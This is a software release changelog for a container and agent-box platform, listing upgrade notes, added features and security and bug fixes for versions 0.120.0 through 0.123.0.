- **`containarium move` no longer fails at the first copy with `--instance-only can't be passed when the source is a snapshot`.** The move snapshots the container, then copies that snapshot to the target. It passed `--instance-only` on that copy, which Incus rejects when the source is a snapshot, so the move stopped in its first phase before anything reached the target. The flag is dropped: a snapshot source already copies as a standalone instance, without the other snapshots. A new test runs the real command line against an `incus` stand-in that applies the same rule, because every other move test substitutes a fake runner and never exercised it.

## [0.123.0] - 2026-10-31

### Upgrading

- **Legacy `backups:write` verifier tokens stop working** (#3219). Releases v0.120.1 through v0.122.0 still accepted them and logged a deprecation line; that window has ended: `VerifyBackup` and the `verify_backup` MCP tool now require `backups:verify`. Before upgrading, re-mint each verifier token on the daemon host with `containarium token generate --username <tenant> --roles user --scopes backups:read,backups:verify --expiry 720h --secret-file <jwt-secret-file> --raw`, switch the job to the replacement and revoke the old token. A legacy scoped token receives `PermissionDenied` (HTTP 403); the RPC error includes re-mint instructions. Create, restore, delete and prune still require `backups:write`. The legacy authorization and deprecation-log branches, including the unused matched-scope and MCP alternate-scope helpers, have been removed.
- **`BUILD_TOOLS` runs need a managed toolchain release on each Incus host** (#3285, #3164; this note was added after release, #3361). From this release, a `StartBoxRun` at tool-access level `build_tools` is refused with `FailedPrecondition: managed toolchain mount /opt/containarium/toolchains: ...` unless the host has a toolchain release installed. A binary-only upgrade (`containarium backends upgrade`, sentinel auto-update, `scripts/deploy-binary.sh`, `scripts/redeploy-workhorse.sh`) does not install one. On each Incus host, download `toolchains-linux-<arch>.tar.gz` and its `.sigstore.json` from the same GitHub release, verify it with `cosign verify-blob`, extract it and run `sudo bash install.sh` from the extracted directory; the exact commands are in `docs/MANAGED-TOOLCHAINS.md` ("Install on each host"). Check with `readlink /opt/containarium/toolchains/current`. Runs at `none` and `full_sudo` are unaffected.

### Added

- **A shared late-install helper for Postgres-backed store families** (#3326; part of #2855, option C of #2824). After a degraded start, a store family registered with the helper is installed in the running daemon once Postgres answers: one shared pool and one backoff loop (5 s doubling to 60 s) serve every pending family, each family's install is retried until it succeeds and then never runs again, and its readiness entry under `grpc.health.v1` turns from `NOT_SERVING` to `SERVING` without a restart. Registered families are listed by `containarium doctor`, the cloud status probe and `/v1/health` from the registry rather than a hard-coded list, and the DEGRADED reason no longer claims every store stays off until the daemon restarts. With `CONTAINARIUM_RESTART_ON_POSTGRES_RECOVERY=1` the self-restart is held while a registered family is still recovering in-process, so it cannot close a pool under a late install; once nothing is pending it remains the fallback for families that do not recover in-process. No store family is migrated by this change (the guardrail and coding-tool egress policy stores keep their #2483 retry); the secrets, token-revocation and tracker families follow.
- **`StartBoxRun` command mode, and `code run --command` (#3322).** `StartBoxRunRequest.command` runs a shell command on the box in the engine's place: `timeout -k 5 <timeout_seconds> sh -c '<command>'` (default 900 s, at most 3600; exit code 124 when the budget ends it), detached with the same record, log, listing, tailing and stop as an engine run. No engine starts, no agent credential is loaded and the run user's agent sign-in is not required; the box's `code.json` is not consulted. Identity and tool access are an engine run's (the run user with its level's sudo grant on a box with a recorded level, the owner otherwise). `command` is mutually exclusive with `prompt`, `session_id`, `continue_session`, `structured_output` and `model`; `timeout_seconds` is valid only with it. Capability `box_run_command` in `SystemInfo.capabilities`. The CLI form is `containarium code run <box> --command '<text>' [--timeout 15m]`, over SSH as the box's own user. See `docs/BOX-RUN-API.md`, "Command mode".
- **`--peers` accepts `id=host:port`, so a static peer can be a `move` target.** A peer given as plain `host:port` is keyed by its address, which `move --target` takes as the backend ID and then looks up as an incus remote of the same name. A remote name cannot contain a colon, so an address-only peer could never be moved to. With an explicit id the peer is keyed by that id instead (for example `--peers backend-b=10.0.0.12:8080`, with `incus remote add backend-b ...` on the source). The id must be letters, digits, `.`, `_` or `-`, and cannot start with `tunnel-` (reserved for sentinel-discovered peers). The daemon refuses to start on a malformed `id=` entry, two peers that share an id, one address under two ids, or an id equal to its own backend id, or a port outside 1-65535 in an `id=` entry. Sentinel discovery never removes or re-addresses a static peer. Address-only entries behave as before, including a blank entry from a trailing comma, which is ignored, and an entry repeated exactly, which is collapsed.

- **The daemon removes stale per-run checkouts of platform-started runs, and `containarium code sweep-checkouts <box> [--dry-run]` runs that sweep once** (#3296). A platform run clones into `~/work/<repo>-run-<8 hex>` and nothing removed those directories. The daemon now sweeps every running box with a platform-started run (a recorded tool-access level or a run record) hourly and after `StopBoxRun` ends a run, in the owner's and the run user's `~/work`. It removes only directories whose name matches `^[A-Za-z0-9._-]+-run-[0-9a-f]{8}$`, whose newest modification is older than the new daemon flag `--run-checkout-max-age` (default `168h`; `0` turns the sweep off), that no process has as its working directory and that are not a live run's. A person's own `~/work/<repo>` is never touched, symlinks are never followed or removed, every guard is checked again in the box right before removal, and each removal is logged with the directory's name and size. `SweepBoxRunCheckouts` (`POST /v1/containers/{username}/code-run-checkouts:sweep`) has the same access as `StopBoxRun`; `dry_run` lists exactly what a real sweep would remove. See `docs/BOX-RUN-API.md`.

- **`run_crew` MCP tool takes `model_overrides`, and graph runs carry it to their nodes** (#3265, #3264; part of #3259). The MCP argument is an object of skill id to model id, the same shape as `crew run --model <skill-id>=<model-id>`; absent or empty sends nothing and a member with no entry keeps its skill's own model. A non-object, a non-string value or an empty skill or model id is refused with an error naming the argument. For a `graph` run the earlier refusal is dropped: a skill node passes its entry through (`RunAgentSkillRequest` gains an optional `model`, with the same plain-id and named-engine rules as a crew member), a crew node inherits it, override keys are checked against the skills the graph's nodes use before any node starts, and `CrewRun.member_models` reports each node's model.
- **Managed build tools shared across boxes** (#3164, #3285). Each Incus host installs one pinned toolchain release (Go with gofmt, Node, npm, pnpm, buf, protoc, staticcheck) under `/opt/containarium/toolchains`, and boxes bind-mount that directory read-only, so the tools use host storage once instead of each box's root filesystem. Exact versions and checksums are in `scripts/toolchains/tools.lock.json`. See `docs/MANAGED-TOOLCHAINS.md`.
- **Debian 13 is a supported host OS** (#3291). `hacks/install.sh` accepts Debian 12 and 13, no longer requires the Ubuntu-only `software-properties-common`, takes the Incus repository codename from `VERSION_CODENAME`, pins the distribution's own Incus packages by origin, treats `zfsutils-linux` as optional and skips ZFS setup when the kernel has no `zfs` module.

### Changed

- **`SubmitTrackerChangeFiles` adds a commit to an existing head branch and reuses its open change request** (#3288). A second call for the same `head_branch` used to fail: the commit was built on the base branch, so the non-forced push was rejected once the branch had commits, and GitLab refuses a second open merge request for a source branch. Now, when `head_branch` already exists on the remote, the daemon fetches it and builds the new commit on its tip, so the push is a fast-forward that keeps the earlier commits; files identical to the tip's add nothing. The push is still never forced: if the tip moves between fetch and push, the call fails with `ABORTED`, says the branch moved, and leaves the remote as the other writer left it. When `head_branch` already has an open change request in the connection's own project (GitHub: `pulls?head=<owner>:<branch>&state=open`; GitLab: `merge_requests?source_branch=<branch>&state=opened`; a fork's same-named branch never matches), that change is returned and its title, description and draft state are left alone; a branch whose earlier change was merged or closed gets a new one. The audit row records `reused_change`. A head branch that does not exist yet behaves as before. `GetTrackerChange` now also fills `branch` (the pull request's head ref, the merge request's source branch) on both providers.
### Fixed

- **`containarium info` shows total and available host memory over HTTP and gRPC** (#3292). The HTTP system-info response now uses the generated protobuf types with ProtoJSON decoding, including quoted int64 values and unknown fields from newer daemons. CPU budget, storage pools and managed-backup-key detection use the same typed response; an unreported memory total omits the memory block.

- **Manual recovery after a failed Kubernetes shared-volume change is documented** (refs #3297, follow-up to #3282). A failed suspension wait can leave a previously running box stopped even when repeating attach or detach reports success. The [K8s recovery procedure](docs/K8S-AGENT-BOX-RUNTIME-DESIGN.md#recovering-a-failed-shared-volume-change-3297) explains how to confirm the current suspension, explicitly resume the affected Sandbox, and verify the new Pod's mounts. Automatic recovery remains a decision in #3297.

- **A daemon that started without Postgres keeps reporting degraded after the HTTP gateway takes over** (#3044). `/health` now reads the existing core Postgres startup readiness instead of returning `healthy` unconditionally after startup. It stays HTTP 200 so liveness probes and tunnels keep the backend reachable, with a fixed `postgres unavailable` reason until the skipped stores are restored through a daemon restart. The operator runbook documents rejected policy mutations, manual recovery and the existing opt-in supervised restart; general recovery without restarting remains #2855.

- **A shared-volume attach or detach on a running Kubernetes box no longer fails on one transient read error while waiting for the box to suspend** (#3282 post-merge review, refs #3297). The wait for the Sandbox's `Suspended` condition used to give up on the first failed read, which left the box suspended with the new mounts already written; it now retries failed reads until the existing 2-minute limit and reports the last read error if that limit is reached. A deleted Sandbox still ends the wait at once. The box is still left suspended, and not resumed, when the wait itself fails; whether and how to recover that case is open in #3297.

- **A backend outage no longer restarts a healthy sentinel** (#1139, part of #2783; #3227). The watchdog's local self-check used an unmatched SNI, which fell through to the normal backend fallback, so a backend that accepted TCP but stopped answering TLS exhausted the watchdog threshold and the sentinel exited. The SNI router now closes the watchdog's ClientHello before any tenant lookup or dial. A genuinely stalled local mux or dispatch path still triggers recovery, pinned by a test. Not yet verified on a deployed sentinel: `docs/testing/sentinel-outage-recovery.md` and `scripts/ci/sentinel-outage-smoke.sh` are the pass.

### Removed

- **The deprecated bridge-DNS flags are removed** (#2735, slice D of #2263). `--bridge-dns-reconcile`, `--bridge-dns-create` and `--dns-passthrough-host` were hidden no-ops starting in v0.120.0. Remove them from custom systemd units and startup scripts before upgrading: the daemon now rejects them as unknown flags. The shipped startup templates already omit them. `--ssh-host` and the kernel hairpin rules are unchanged.

## [0.122.0] - 2026-10-29

### Added

- **`GetBoxRunUserStatus` and `containarium tool-access run-user <username>`: read-only pre-check of the run user's sign-in** (#3274). `GET /v1/containers/{username}/run-user/status` reports the same probe `StartBoxRun` refuses on (`RUN_USER_NOT_SIGNED_IN` / `RUN_USER_SIGN_IN_EXPIRED`), without queueing a run or creating the run user, so a caller can show a box's readiness before a run is refused. The response carries `run_user`, `tool_access_recorded`, `run_user_exists` and `state` (the existing `CodeCredentialSource`: interactive, api-key, none, expired). A box with no recorded level reports `tool_access_recorded: false` and no state; a recorded box whose run user is not created yet reports `none`, which is what its first run would refuse on. The credential's source is named, never a value. Same access as `StartBoxRun` (`ssh:write`, owner or collaborator). A box whose recorded level the daemon cannot enforce gets the same `FAILED_PRECONDITION` as a run, and an unreadable level or failed probe is `UNAVAILABLE`, never reported as "not signed in".
- **The terminal route takes `as_run_user=true`, opening the sign-in terminal as the unprivileged run user** (part of #3275). `GET /v1/containers/{username}/terminal?as_run_user=true` logs in as the run user (`ctn-run`) instead of the box's login user, so the person completes Anthropic's own `claude auth login` as the user platform runs execute as, without `ssh` and `sudo -iu`. Honoured only when the box has a tool-access level recorded and the run user already exists (created by the box's first platform run); otherwise the request is refused before the upgrade with `409`, and an unreadable level or failed check is `503`, never a silent fallback to the login user. The same bearer, tenant check and origin rule apply, the flag is forwarded to a peer backend, and the daemon still never reads, copies or refreshes a login. Omitted or `false` keeps today's behaviour. Reporting the result afterwards is the read-only run-user status ask (#3274).

- **The `create_backup` MCP tool takes `require_encryption`** (#3214). A thin wrapper over the same `CreateBackupRequest.require_encryption` field as `backup create --require-encryption` (#3169): when true, a backup that would be stored unencrypted is refused with `FAILED_PRECONDITION` before any container is touched. Default false.

### Fixed

- **REST errors carry the gRPC status details again** (#3277). The error handler the gateway serves every `/v1` route with wrote only `error` and `code`, dropping the typed details a handler attaches, so a REST caller could not see the `RUN_USER_NOT_SIGNED_IN` / `RUN_USER_SIGN_IN_EXPIRED` reason on a refused box run and had to match message text. The body now also has `message` and `details` in grpc-gateway's default shape (`@type` plus the detail's fields); `error` and `code` (the HTTP status) are unchanged, and an error with no details has no `details` key. The sign-in refusal test now goes through the handler the daemon serves instead of the default one.
- **Miner-signature findings now belong to one container** (#2778). The dedupe subject includes the container (`container:<container>:<kind>:<pattern>`), so two boxes of one tenant matching the same signature have separate findings and response records. Releasing one cannot overwrite or resolve the other's `APPLIED` response; re-fires on the same box still dedupe, and evidence retains the signature-only `matched` value. The responder no longer tracks other boxes' queued jobs or settles a shared finding when those jobs drain. Existing shared findings and their persisted actions remain releasable through the legacy holder checks; active restrictions are not migrated or discarded. No schema or protobuf change.
- **A revoke that fails closed on an unreadable home root no longer returns the path and os error to the caller** (follow-up to #3270, refs #3241, closes #3276). The error said `read <home root>: <os error>`, telling any caller the daemon's home root was unreadable. It now returns a fixed message (`ErrHomeRootUnreadable`) and logs the path and error in the daemon log. The revoke still fails closed and `errors.Is` still matches.

- **A revoke that fails closed on an unreadable account no longer names that account to the caller** (follow-up to #3268, refs #3241). The error returned to an `RemoveSSHKey` or `SetSSHKeys` caller said which account's `authorized_keys` could not be read and why, disclosing another tenant's account name and filesystem state. It now says only that an account's `authorized_keys` could not be read and to check the daemon log, which carries the account and the underlying error. The revoke still fails closed.

- **An unreadable bridge master no longer keeps an already-known carrier bridge trusted** (#3251, security; follow-up to #3212). When a managed veth's bridge master cannot be read, the network-policy pass now also removes an installed `trusted_iif` entry for a bridge that a managed veth read before the unreadable one is enslaved to. Other installed entries are still kept, and nothing new is trusted. `docs/security/NETWORK-ISOLATION-DESIGN.md` states the narrowed fail-open.

## [0.121.0] - 2026-10-29

### Added

- **`RunCrewRequest.model_overrides` and `crew run --model <skill-id>=<model-id>`: a per-run model per crew member, reported in `CrewRun.member_models`** (part of #3259). Precedence: the override, then the skill's own `model`, then `CONTAINARIUM_AGENT_MODEL`, then the engine default. A plain id is required (`INVALID_ARGUMENT`), a member with no named engine is `FAILED_PRECONDITION` (a model only reaches the box with a named engine), a key outside the crew is `INVALID_ARGUMENT`, and `graph` runs refuse it for now. All refused before any member is provisioned. No tier names or ids are enumerated.
- **`StartBoxRun` takes a per-run `model`, and `BoxRun` reports it** (part of #3259). `StartBoxRunRequest.model` runs the Claude Code engine with `--model <id>`; empty keeps the engine's default exactly as before. The id is opaque (no tiers are enumerated), must be a plain id (`[A-Za-z0-9][A-Za-z0-9._:/[]-]{0,127}`, else `INVALID_ARGUMENT`), and any other engine is `FAILED_PRECONDITION`. `BoxRun.model` (from the run record) names the id the run was started with. Advertised as capability `box_run_model`; check it before sending the field to an older daemon.

### Fixed

- **`StopContainer` / `StartContainer` are idempotent and return typed errors** (#3242). Stopping an already-stopped instance (or starting an already-running one) is now a no-op success with a message naming the case (`... was already stopped` / `... was already running`) instead of `500` / gRPC `Unknown` ("The instance is already stopped"). The state is read first, and re-read when the backend's stop or start fails, so two racing callers both succeed; any other failure is still an error. A no-op sends nothing to the backend and skips the post-change work: `stopped_at` is not re-stamped (so a redundant stop no longer postpones the stopped-to-delete timer), the encryption key is not dropped again, and no event is emitted; a no-op start skips the last-started stamp and secret re-delivery. Remaining failures carry a gRPC code: a missing instance is `NotFound`, an unreachable backend `Unavailable`, any other backend failure `Internal`. No proto change. The Kubernetes runtime path is unchanged.
- **A home the SSH key scan cannot read is no longer read as "no account holds this key"** (refs #3241, security; item (c), follow-up to #3222). `ScanAuthorizedKeys` skipped, silently, a symlinked home and any `authorized_keys` that failed to open, so a revoke could take effect while that account still held the key. The scan now returns the accounts it could not read (a symlinked home, `.ssh` or `authorized_keys`, or an open or read error other than "does not exist") alongside the keys it did read. The revoke guard (`FileHolders`) fails closed: a readable holder still refuses the revoke, otherwise any unreadable account other than the caller's own makes the revoke an error and leaves the registry entry and `authorized_keys` unchanged, until the home is fixed. The startup backfill does not fail for one bad home: it logs and skips that account and registers the rest, so only the skipped account's keys are refused as unknown until it is fixed and the daemon restarts.
- **The `RemoveSSHKey` / `SetSSHKeys` help, REST quickstart, MCP description and API descriptions now say that a revoked registry entry is replaced by the next registration** (#3187 review follow-up, docs only). They said the first account to register a key owns its entry; that holds only while the entry is active or released. After a revocation the next account to register the key owns it (`PGKeyStore.Register`).

- **`containarium backup status` no longer exits non-zero for tenants a managed backup key already encrypts** (#3213). `GetSystemInfo` gains a typed `managed_backup_key_configured` field (set when `CONTAINARIUM_BACKUP_KMS_KEY_NAME` is configured); when it is true, a tenant with no registered age recipient is reported `✓` and does not fail the exit code. A daemon without a managed key still fails such tenants, if the lookup fails (transport error, caller may not read system info) `backup status` warns and reports those tenants as "encryption not confirmed", still exiting non-zero; an older daemon answers without the field, which reads as no managed key (no warning, `✗` UNENCRYPTED). `docs/DB-BACKUP-OPERATIONS.md` updated.
- **A shared SSH key's registry entry no longer stays active with no holder, and ownership compares the user id** (#3217, security; the gap #3222 left). When the owner of an `ssh_keys` entry dropped a key another account still held, the revoke was skipped but the dropper stayed the owner, so the other holder's later drop was a non-owner's and changed nothing: the entry stayed active after the last holder removed the key. Now the owner's skipped revoke releases the entry: it stays active for the other holder but has no owner, the next account to register the key (`AddSSHKey`, `SetSSHKeys`, a collaborator or box-create key) takes it over and keeps its `created_at`, and a drop of an entry with no owner revokes it once no other account holds the key. While another account holds it, no drop revokes a released entry, so dropping a key you never held, or re-adding and then dropping it, still cannot cut the holder off. Ownership now compares `user_id` for an owner account: a box user owns an entry their own collaborator account (`<owner>-container-<user>`) registered on another box, so their drop revokes it once that account no longer holds the key. A dropping login of the collaborator form still matches by username only, because the user id in it is the collaborator name a box owner chose. The holder check still compares accounts, so a person's collaborator account holding the key keeps it active. The revoke now reads and writes the entry in one transaction under a row lock. Schema: `ssh_keys` gains a nullable `released_at` column, added in place on daemon start (additive; reversible with `ALTER TABLE ssh_keys DROP COLUMN released_at`, and an earlier daemon ignores the column and treats a released entry as its last owner's).
- **The offline installer no longer fails on a fresh host with `Pathname to install is not absolute`, and stops when the bundled packages do not install** (#3258, #3260). With `--no-download`, apt only uses archives already in its cache, and local file arguments alone do not populate it, so on a fresh host apt handed dpkg a bare filename and failed; the installer then printed success anyway because the critical-command checks passed on stubs. The installer now uses the verified bundle itself as the archive cache (`-o Dir::Cache::archives=<bundle apt dir>`), keeping downloads disabled, and exits with an error when installing the bundled `.deb` files fails instead of warning and continuing. A regression using real apt with an isolated state and two local debs with a dependency runs in the `offline-bundle` workflow.
- **The offline bundle build no longer reports a requested package missing when its name sits early in a large closure** (#3236, #3255). The closure checker piped the package list into `grep -q`, which stops reading at the first match; with `pipefail` and a list larger than a pipe buffer, the writer got SIGPIPE and the successful match was rejected. Requested names are now checked against a set of the concrete downloaded `Package` names. `Provides` entries still resolve dependencies but can no longer stand in for a requested package's own `.deb`. Three regression cases were added to the offline-bundle test suite.

## [0.120.2] - 2026-10-29

### Fixed

- **`containarium info` over HTTP decodes `SystemInfo` again** (#3250). grpc-gateway renders proto `int64` as a quoted decimal string, so `totalMemoryBytes` / `availableMemoryBytes` failed the whole response unmarshal and the command printed only `json: cannot unmarshal string into Go struct field ... totalMemoryBytes`. Both fields now carry `json:",string"`; `TestGetSystemInfoDecodesQuotedInt64` decodes a recorded gateway body; `TestGetUnscopedTokenReportDecodesQuotedInt64` does the same for the `token unscoped-report` response.
- **An unreadable bridge master no longer leaves a managed veth trusted as an uplink** (#3212). When the bridge a managed veth is enslaved to cannot be read (a sysfs error other than "no such file"), the network-policy pass still removes installed `trusted_iif` entries whose interface is itself a managed veth, and still adds no new trust. Other installed entries are kept, so an already-trusted bridge carrying instance veths stays trusted while the error persists; `docs/security/NETWORK-ISOLATION-DESIGN.md` states this.
- **Dropping an SSH key no longer revokes it while another account still holds it** (#3222, security; the registered-first order of #3187). The registry's first-registration-wins ownership let an account register another person's public key before that person did, own the entry, and revoke it with `RemoveSSHKey` while the key was still in the other person's own `authorized_keys`. A revoke that would take effect (the caller owns an active entry, or the key has no entry) is now skipped while any other account holds the same public key in its `authorized_keys`: `RemoveSSHKey` and `SetSSHKeys` remove the key from the caller's own file only, leave the entry active, succeed, and do not say which account holds it. The holder lookup reads the `authorized_keys` files, not the registry. The sole holder's revoke and a non-owner's drop (which never changed the entry) behave as before. Collaborator accounts (`<owner>-container-<collab>`) are separate accounts: a revoke by one does not revoke another's identical key, and each counts as another holder. Not closed (#3217): when another account owns the entry, a drop still leaves it active, and a dropper who owns an entry another account holds stays its owner after dropping it, so the entry remains active once the last holder removes the key. A revoke of a key with no entry still inserts a revoked entry (when no one else holds it), so a later backfill cannot make it live.
- **The release bundle content gate no longer rejects a good bundle** (part of #3061, #3238). `scripts/bundle/check-bundle-content.sh` piped the whole bundle listing into `grep -q` under `pipefail`; once the listing outgrew a pipe buffer `grep` exited at its first match, the writer died of SIGPIPE, and a present entry read as missing (a good bundle was rejected, nondeterministically). The listing now goes through a temp file; `scripts/ci/test-offline-bundle.sh` has two new cases (a 3000-deb tarball) that failed before the fix. Release-pipeline tooling only; no runtime change.


- **The `VerifyBackup` legacy-scope deprecation log line no longer lets a caller forge log lines** (#3186, follow-up to #3200; the released 0.120.1 still logs the unquoted form, so a grep written against that format must change). The `user` and `id` fields in `[backup] DEPRECATED: VerifyBackup authorized by legacy scope backups:write ...` were written unquoted, so a newline in the request `id` could inject a second, attacker-shaped line into the daemon log. Both are now `%q`-quoted, so the line reads `user="<tenant>" id="<backup-id>"`; anything that greps for the old `user=<tenant> ` form should match the quoted form (`scripts/backup-scoped-token-e2e.sh` and `docs/DB-BACKUP-OPERATIONS.md` are updated).

- **`containarium.backup.last_success_age_seconds` no longer exports a series for a tenant with no container on the host** (refs #3234). A tenant that moved to another host or was deleted used to keep a growing-age series on the old host forever, so per-tenant staleness alerts paged for backups that were healthy elsewhere. The series now covers only tenants whose `<username>-container` exists on this host (running or stopped); stored backups and index entries are untouched. **This changes what "absent" means:** a missing point is "no stored backup" or "tenant not expected here", never fresh. A tenant whose container exists but whose backups broke still shows a growing age, and if the container list cannot be read on a tick nothing is dropped. `containarium.backup.health_read_failures` is unchanged. The runbook's "Backup-health alert" now documents the ghost series and scopes the policy by `backend_id` as well as `username`.
- **`scripts/backup-scoped-token-e2e.sh` fails under `CI` when `CONTAINARIUM_BACKUP_E2E_DAEMON_LOG` is unset** (#3186, review follow-up to #3200). It used to print SKIP and pass, so a lane could silently skip the deprecation-log check; the incus-create lane now passes `CI` through its `sudo env` line so the guard can fire there. Local runs still skip with a message.
- **The SSH key registry can no longer be built without its holder check** (refs #3241, security hardening; follow-up to #3222). `sshauthz.NewPGKeyStore` now takes the `HolderLookup` as a required argument (the `WithHolders` setter is gone) and fails with `ErrNoHolderLookup` when it is nil, and `Revoke` on a store without one errors instead of skipping the check. New integration tests show an unreadable home root makes `RemoveSSHKey` and `SetSSHKeys` fail with the registry row and `authorized_keys` unchanged. Also tidies the `SetSSHKeys` doc comment.
- **The `VerifyBackup` deprecation log line quotes the user and the backup id** (#3186 review follow-up). The line (`[backup] DEPRECATED: VerifyBackup authorized by legacy scope backups:write ...`) now prints both with `%q`, so a backup id containing a newline can no longer forge a second log line. Anything grepping the 0.120.1 format `user=<tenant> id=<id>` must match `user="<tenant>" id="<id>"` instead. `scripts/backup-scoped-token-e2e.sh` now fails under `CI` when `CONTAINARIUM_BACKUP_E2E_DAEMON_LOG` is unset instead of skipping the deprecation-log check.
- **Documented: `scripts/backup-all-tenants.sh` exits 3 when any tenant's dump is stored unencrypted** (#3213). Every tenant is still backed up; exit 1 for a failed tenant takes precedence, and a clean run is exit 0. `containarium backup create` itself prints `Encrypted: no` and a warning but does not change its exit code (only `--require-encryption` makes it fail). The exit code is unchanged by this entry.

## [0.120.1] - 2026-10-28

### Added

- **The network-policy daemon no longer trusts an interface that carries instance veths as an uplink** (refs #3185). An interface that is a managed veth, or the bridge a managed veth is enslaved to, is dropped from `trusted_iif` whether it came from the default route or from `CONTAINARIUM_NETWORK_POLICY_UPLINKS`; a frame the host routes back through the instance bridge can no longer seed an inbound flow. The daemon warns once per refused interface and logs the trusted set whenever it changes. If a managed veth's bridge cannot be read (a sysfs error other than "no such file"), the pass makes no change: no new uplink is trusted and the installed set is left as it is (an already-trusted bridge stays trusted while the error persists), and the error is logged once. `docs/security/NETWORK-ISOLATION-DESIGN.md` now states that default-route detection misses policy-routing tables, extra ECMP hops and private/VPN interfaces without a default route, and that this fails closed (dropped replies, not a bypass).

- **The peer-to-peer plain-HTTP state is now visible** (part of #3079). A daemon whose peer mTLS did not come up (no peer CA on the sentinel, or the bootstrap skipped) logs one notice, `peer mTLS not enabled: peer-to-peer calls use plain HTTP`, instead of a `bootstrap failed` line that read as a fault; this is a supported setup. `GetSystemInfo` gains a typed `peer_transport` field (`PEER_TRANSPORT_HTTP` / `PEER_TRANSPORT_MTLS`, unset on a daemon with no sentinel URL and no peers) and the daemon exports a `containarium.peer.mtls.enabled` gauge (1 or 0). Both describe the daemon-to-peer calls only. No flag to make a failed bootstrap fatal yet. See the Phase 0 operator runbook.

- **A backup stored without encryption is now loud, and can be refused** (#3169). When a tenant has no age recipient registered (and the daemon has no managed backup key), `backup create` prints `Encrypted: no` and a `WARNING ... UNENCRYPTED` line, the daemon logs `[backup] WARNING UNENCRYPTED`, `backup list` shows `NO` in a new `ENCRYPTED` column (before `VERIFIED`; the ID stays first) and `backup get` prints `Encrypted: NO`. `scripts/backup-all-tenants.sh` prints `WARNING UNENCRYPTED tenant=<name>` per tenant and a closing `N/M tenant(s) stored UNENCRYPTED: ...` summary, backs up every tenant, then **exits 3** (exit 1 for a failed tenant still takes precedence) — a behaviour change for runs that used to end 0 with a plaintext tenant. New `backup create --require-encryption` (proto `CreateBackupRequest.require_encryption`) fails such a backup with `FAILED_PRECONDITION` before any container is touched, so no object is written; `CONTAINARIUM_BACKUP_REQUIRE_ENCRYPTION=1` passes it from the nightly script. Default off. New `containarium backup status` lists tenants in `backup-tenants.conf` with no registered recipient on the daemon and exits non-zero if any. The backup runbook and the host-to-VM migration runbook now say that registered secrets do not travel with a copied container.

- **A narrower `backups:verify` scope for backup-verifier tokens** (#3186). This version introduced `backups:verify` for `VerifyBackup` and the `verify_backup` MCP tool, separate from the `backups:write` grant for create, restore, delete and prune. From v0.120.1 through v0.122.0, legacy `backups:write` verifier tokens were also accepted and logged as deprecated to give operators one release to re-mint with `--scopes backups:read,backups:verify`. That compatibility path has since been removed by #3219; see the upgrading entry above and `docs/DB-BACKUP-OPERATIONS.md` for the replacement token command.

### Fixed

- **A port-scoped virtual-patch deny can no longer be evaded with an IP option or fragmentation** (#3166). The eBPF sender hook read the destination port for a deny rule without regard to IP options or fragments, so a box could slip past a port/proto-scoped deny by adding an IP option (the port was then not read and the rule did not match). The deny now shares the inbound-reply parser's guard: a TCP/UDP packet whose ports cannot be read matches a port-scoped rule on its address and proto alone (fails closed); the allow-list is unchanged. Flow accounting no longer tallies fragments, and an options-bearing non-fragment is tallied under ports 0. Behaviour changes to know about: a fragmented flow to a denied host and proto is denied even if its real port differs, because fragments carry no readable port; and a legitimate packet whose L4 header lies outside the linear skb data (truncated or paged) is now denied when a port-scoped rule exists for that host and proto, where it used to be silently allowed. Rules with no port are unaffected. Needs a rebuilt `netpolicy.bpf.o`.
- **`deploy-binary.sh` validates `HEALTH_TRIES` / `HEALTH_INTERVAL` before its first remote call** (part of #3108, follow-up to the sentinel health check). A bad value now stops the script at the top, before the build, any `gcloud` call or the upload, instead of when the install command is built; the install step still checks again. Both must be plain decimal integers without leading zeros: `HEALTH_TRIES` 1 to 9999, `HEALTH_INTERVAL` 0 to 9999 (a bare `0` is valid; `05` is rejected for both). A set-but-empty `HEALTH_INTERVAL` and values over four digits are rejected with a message instead of failing inside `[ ]` on the host. The rejected value is printed shell-quoted, so a control character cannot reach the terminal. The rollback test covers each case and that no remote command runs on a bad value.

- **Dropping an SSH key no longer revokes another account's registry entry** (#3187, security; found in review of #3137). `RemoveSSHKey` and `SetSSHKeys` revoked a dropped key in the `ssh_keys` registry by fingerprint, whoever had registered it, so a tenant could add another account's already-registered public key to its own box, drop it, and revoke that account's key. A revocation now applies only when the dropping account owns the registry entry; the check is part of the registry upsert, so it cannot race a re-registration, and a revoke that leaves another account's entry active is logged. Not closed by this change (#3217): the registry has one entry per key and the first account to register a key owns it, so an account that registers another person's public key before that person does still owns the entry and can still revoke it, and in that case (or when the person's own collaborator account registered the key first) the person's own drop of the key leaves the entry active. A key with no entry still gets a revoked entry, so a later backfill cannot make it live. `RemoveSSHKey` now also revokes before it edits `authorized_keys`, as `SetSSHKeys` does: a registry failure leaves the key in the file and the caller's retry repeats the revocation. `PUT /v1/containers/{username}/ssh-keys` is now in `docs/REST-API-QUICKSTART.md`.

### Security

- **`github.com/go-jose/go-jose/v4` v4.1.6** (CVE-2026-116587), clearing a high-severity denial of service when parsing JWKs that contain RSA keys. The module is an indirect dependency (v4.1.5 until now) and is linked into the `containarium` binaries, so the container image scan (Trivy, which runs on a release tag) reported it against the daemon image. The `govulncheck` gate was already green: it found no call to the affected code path.

## [0.120.0] - 2026-10-28

### Upgrading

- Scoped policy writes now require the `network-policy:write` scope (#3165), including the existing full-policy `Set`/`Patch`/`Delete` and signature mutation RPCs that previously needed only the admin role. A token minted with an explicit scope list that omits `network-policy:write` loses those writes on upgrade; mint a new token adding that scope (or keep using legacy unrestricted admin credentials, which are unaffected). `containarium token inspect` output shows a token's scopes; a scopes-restricted token created before this change that lists `network-policy:read` but not `network-policy:write` must be re-minted before it can change policies again.
- Answering a box run's permission requests now requires a token carrying both `ssh:write` and `code:answer` (#3191). This covers `containarium code answer`, the inline answers in `code attach`, the MCP `code_answer` tool and `AnswerRunInput` itself. `code:answer` is matched literally: a login token, a token with no scopes claim and a `*` token are all refused with `PermissionDenied` ("scope required: code:answer"), even for the box owner, so anyone who answers with such a token today must switch. Mint an answering token where the agent on the box cannot read it, for example on the daemon host: `containarium token generate --secret-file <jwt-secret-file> --username <you> --scopes ssh:write,code:answer --expiry 24h --raw`, then pass it with `--token` or `CONTAINARIUM_TOKEN`. Skill and crew run tokens never carry `code:answer`, whatever the caller or the skill manifest grants, and `ExchangeDelegatedToken` (`containarium token delegate`) grants it only to a caller that holds it literally, so a `*` token cannot be exchanged for one.

### Added

- Atomic, revision-checked cross-Tenant ingress grants/revokes across CLI, REST, gRPC and Host MCP, preserving all other policy fields and reporting enforcement separately from TCP tests. No network stack or table migration change.

